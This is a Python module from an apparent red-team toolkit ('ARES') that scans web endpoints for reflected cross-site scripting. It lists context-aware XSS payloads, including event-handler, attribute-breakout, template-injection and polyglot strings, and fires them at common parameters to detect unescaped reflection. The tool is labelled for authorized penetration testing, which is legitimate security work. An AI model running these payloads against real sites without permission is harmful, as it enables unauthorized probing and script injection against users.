"""ARES Red Team - Cross-Site Scripting (XSS) Detection
Reflected, stored, and DOM-based XSS detection with context-aware payloads.
For authorized penetration testing exercises only.
"""

from __future__ import annotations
import asyncio
import re
import urllib.parse
from dataclasses import dataclass, field
from typing import Optional

from tools.red.web_exploit import _http_request


@dataclass
class XSSResult:
    vulnerable: bool = False
    xss_type: str = ""  # reflected, stored, dom
    param: str = ""
    endpoint: str = ""
    payload: str = ""
    context: str = ""  # html, attribute, script, url
    evidence: str = ""

    def to_dict(self):
        return {k: v for k, v in self.__dict__.items() if v}


# Unique marker for detecting reflection
MARKER = "ARES7x7"

# Context-aware XSS payloads
XSS_PAYLOADS = {
    "html": [
        f"<img src=x onerror=alert('{MARKER}')>",
        f"<svg/onload=alert('{MARKER}')>",
        f"<details open ontoggle=alert('{MARKER}')>",
        f"<marquee onstart=alert('{MARKER}')>",
        f"<body onload=alert('{MARKER}')>",
        f"<input onfocus=alert('{MARKER}') autofocus>",
        f"<video><source onerror=alert('{MARKER}')>",
        f"<math><mtext><table><mglyph><svg><mtext><textarea><path d=\"M0\"><title><animate attributeName=d values=&quot;alert({MARKER})&quot;>",
    ],
    "attribute": [
        f'" onmouseover="alert(\'{MARKER}\')" x="',
        f"' onmouseover='alert(\"{MARKER}\")' x='",
        f'" onfocus="alert(\'{MARKER}\')" autofocus x="',
        f"' onfocus='alert(\"{MARKER}\")' autofocus x='",
    ],
    "script": [
        f"';alert('{MARKER}');//",
        f"\";alert('{MARKER}');//",
        f"</script><img src=x onerror=alert('{MARKER}')>",
        f"-alert('{MARKER})-",
        f"{{{{constructor.constructor('alert(\"{MARKER}\")')()}}}}",
    ],
    "url": [
        f"javascript:alert('{MARKER}')",
        f"data:text/html,<script>alert('{MARKER}')</script>",
    ],
    "polyglot": [
        f"jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert('{MARKER}') )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert('{MARKER}')//>\\x3e",
        f"'\"><img src=x onerror=alert('{MARKER}')>",
    ],
}

# Parameters commonly vulnerable to XSS
XSS_PARAMS = [
    "q", "search", "query", "s", "name", "username", "email",
    "message", "comment", "text", "title", "body", "content",
    "url", "redirect", "return", "next", "ref", "callback",
    "input", "value", "data", "page", "id", "error", "msg",
]


async def detect_xss(target: str, port: int, path: str, param: str,
                      use_tls: bool = False) -> Optional[XSSResult]:
    """Detect reflected XSS on a parameter."""
    result = XSSResult(param=param, endpoint=path)

    # First check if parameter value is reflected
    test_value = MARKER + "test"
    encoded = urllib.parse.quote(test_value)
    test_path = f"{path}?{param}={encoded}"
    status, body, _ = await _http_request(target, port, test_path, use_tls=use_tls)

    if status == 0 or MARKER not in body:
        return None  # Not reflected

    # Determine reflection context
    context = _detect_context(body, MARKER)
    result.context = context

    # Try context-appropriate payloads
    payloads = XSS_PAYLOADS.get(context, []) + XSS_PAYLOADS.get("polyglot", [])

    for payload in payloads:
        encoded = urllib.parse.quote(payload)
        test_path = f"{path}?{param}={encoded}"
        status, body, _ = await _http_request(target, port, test_path, use_tls=use_tls)

        if status == 200 and _check_xss_success(body, payload):
            result.vulnerable = True
            result.xss_type = "reflected"
            result.payload = payload
            result.evidence = body[:200]
            return result

    return None


def _detect_context(body: str, marker: str) -> str:
    """Detect the context where input is reflected."""
    idx = body.find(marker)
    if idx < 0:
        return "html"

    # Check surrounding context
    before = body[max(0, idx - 50):idx].lower()
    after = body[idx:idx + 50].lower()

    if '<script' in before and '</script>' not in before:
        return "script"
    if 'href=' in before or 'src=' in before or 'action=' in before:
        return "url"
    if '"' in before[-5:] or "'" in before[-5:]:
        return "attribute"
    return "html"


def _check_xss_success(body: str, payload: str) -> bool:
    """Check if XSS payload executed (rendered unescaped)."""
    # Check for key parts of the payload in the response
    dangerous_patterns = [
        r"onerror\s*=", r"onload\s*=", r"onclick\s*=", r"onmouseover\s*=",
        r"onfocus\s*=", r"ontoggle\s*=", r"onstart\s*=",
        r"<script", r"<svg", r"<img\s+src\s*=\s*x",
        r"javascript:", r"alert\(", r"constructor\.constructor",
    ]

    body_lower = body.lower()
    payload_lower = payload.lower()

    # The payload should appear substantially intact
    if "onerror" in payload_lower and re.search(r"onerror\s*=", body_lower):
        return True
    if "onload" in payload_lower and re.search(r"onload\s*=", body_lower):
        return True
    if "<script" in payload_lower and "<script" in body_lower:
        return True
    if "<svg" in payload_lower and "<svg" in body_lower:
        return True
    if "alert(" in payload_lower and "alert(" in body_lower:
        return True

    return False


async def scan_for_xss(target: str, port: int = 80, use_tls: bool = False,
                        paths: list[str] = None) -> list[XSSResult]:
    """Scan multiple endpoints for XSS."""
    if paths is None:
        paths = ["/", "/search", "/login", "/register", "/contact",
                 "/comment", "/feedback", "/profile", "/api/search"]

    results = []
    sem = asyncio.Semaphore(10)

    async def _test(path, param):
        async with sem:
            r = await detect_xss(target, port, path, param, use_tls)
            if r and r.vulnerable:
                results.append(r)

    tasks = [_test(p, pr) for p in paths for pr in XSS_PARAMS]
    await asyncio.gather(*tasks)
    return results


def xss_summary(results: list[XSSResult]) -> str:
    lines = [
        f"\n{'='*60}",
        f"  ARES XSS SCAN",
        f"{'='*60}",
        f"  Vulnerable endpoints: {len(results)}",
    ]
    for r in results:
        lines.append(f"\n  [{r.xss_type.upper():10s}] {r.endpoint}?{r.param}=")
        lines.append(f"    Context: {r.context}")
        lines.append(f"    Payload: {r.payload[:60]}")
    lines.append(f"\n{'='*60}\n")
    return "\n".join(lines)
